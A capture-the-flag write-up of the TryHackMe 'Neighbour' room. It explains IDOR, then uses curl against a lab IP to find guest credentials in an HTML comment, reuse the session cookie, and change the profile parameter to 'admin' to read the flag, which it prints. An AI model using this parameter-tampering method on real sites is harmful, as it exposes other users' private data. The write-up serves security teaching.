# Neighbour — TryHackMe Writeup

**Challenge:** Neighbour  
**Category:** Web  
**Difficulty:** Easy  
**Platform:** TryHackMe  
**Room:** [tryhackme.com/room/neighbour](https://tryhackme.com/room/neighbour)  
**Target OS:** Linux  
**Writeup by:** zham

**Flags:**
- Flag: `flag{66be95c478473d91a5358f2440c7af1f}`

---

## Description

"Check out our new cloud service, Authentication Anywhere. Can you find other user's secrets?"

A web challenge focused on IDOR (Insecure Direct Object Reference). The app has a login page and a profile page. The goal is to access the admin's profile while logged in as a guest.

---

## Prerequisites

- Kali Linux
- TryHackMe VPN connected
- Tools: `curl`

---

## Background Knowledge (Read This First!)

### What is IDOR?

IDOR (Insecure Direct Object Reference) is a vulnerability where an application uses a user-controlled value — like a URL parameter or form field — to directly reference an object such as a database record, file, or user profile, without checking whether the requesting user is actually allowed to access it.

The application authenticates who you are, but never checks what you are allowed to do. So if the URL is `profile.php?user=guest`, nothing stops you from changing it to `profile.php?user=admin` — and the server happily returns the admin's data.

### What is a Session Cookie?

When you log in to a web app, the server creates a session and sends back a cookie that identifies you. On every subsequent request, your browser sends that cookie back so the server knows who you are. Without the cookie, the server treats you as unauthenticated and redirects you to the login page.

In curl, I use `-c cookies.txt` to save the cookie after login and `-b cookies.txt` to send it on follow-up requests.

---

## Step 1: Explore the Web App

I start by reading the login page:

```
┌──(zham㉿kali)-[/media/sf_downloads]
└─$ curl http://10.48.140.192
```

I check the HTML source carefully. Inside the comments I find:

```html
<!-- use guest:guest credentials until registration is fixed. "admin" user account is off limits!!!!! -->
```

The developer left guest credentials in the page source. The "off limits" warning is a clear hint that admin is the target.

---

## Step 2: Login as Guest

I log in using the guest credentials and save the session cookie:

```
┌──(zham㉿kali)-[/media/sf_downloads]
└─$ curl -s -c cookies.txt -X POST http://10.48.140.192/index.php \
  -d "username=guest&password=guest" -L
```

**Result:**
```
Hi, guest. Welcome to our site. Try not to peep your neighbor's profile.
```

Login works. The response also shows the page redirected to `profile.php?user=guest` — which tells me the parameter name is `user`, not `username` or `id`.

---

## Step 3: Access Admin Profile (IDOR)

I reuse the saved session cookie but change the `user` parameter from `guest` to `admin`:

```
┌──(zham㉿kali)-[/media/sf_downloads]
└─$ curl -s -b cookies.txt "http://10.48.140.192/profile.php?user=admin"
```

**Result:**
```
Hi, admin. Welcome to your site. The flag is: flag{66be95c478473d91a5358f2440c7af1f}
```

The app never checks whether the logged-in user is allowed to view the requested profile. It just takes the `user` parameter and looks it up directly — a classic IDOR.

---

## Mistakes Made

### Used ?username=admin instead of ?user=admin
My first attempt was `profile.php?username=admin`, which returned a PHP warning: `Undefined array key "user"`. The correct parameter name `user` was visible in the redirect URL after logging in as guest: `profile.php?user=guest`. I should have checked the redirect before guessing parameter names.

---

## All Flags Summary

| Flag | Location | Value |
|------|----------|-------|
| Flag | Admin profile page `profile.php?user=admin` | `flag{66be95c478473d91a5358f2440c7af1f}` |

---

## Attack Chain Summary

```
curl login page → HTML comment reveals guest:guest credentials
   |
POST login as guest → session cookie saved, redirect to profile.php?user=guest
   |
curl profile.php?user=admin with saved cookie → flag returned
```

---

## Tools Used

| Tool | Purpose |
|------|---------|
| `curl` | Send HTTP requests, save and reuse session cookies |

---

## Key Takeaways

1. **Always read HTML source and comments** — credentials and hints are often left behind by developers in comments or hidden fields
2. **Check redirect URLs** — the redirect to `profile.php?user=guest` revealed the exact parameter name before I even started attacking
3. **IDOR is about missing authorization** — the app knew who I was (authenticated), but never checked what I was allowed to see (not authorized)
4. **Parameter names matter** — `username` and `user` are different; always pull the correct name from the app's own responses rather than guessing
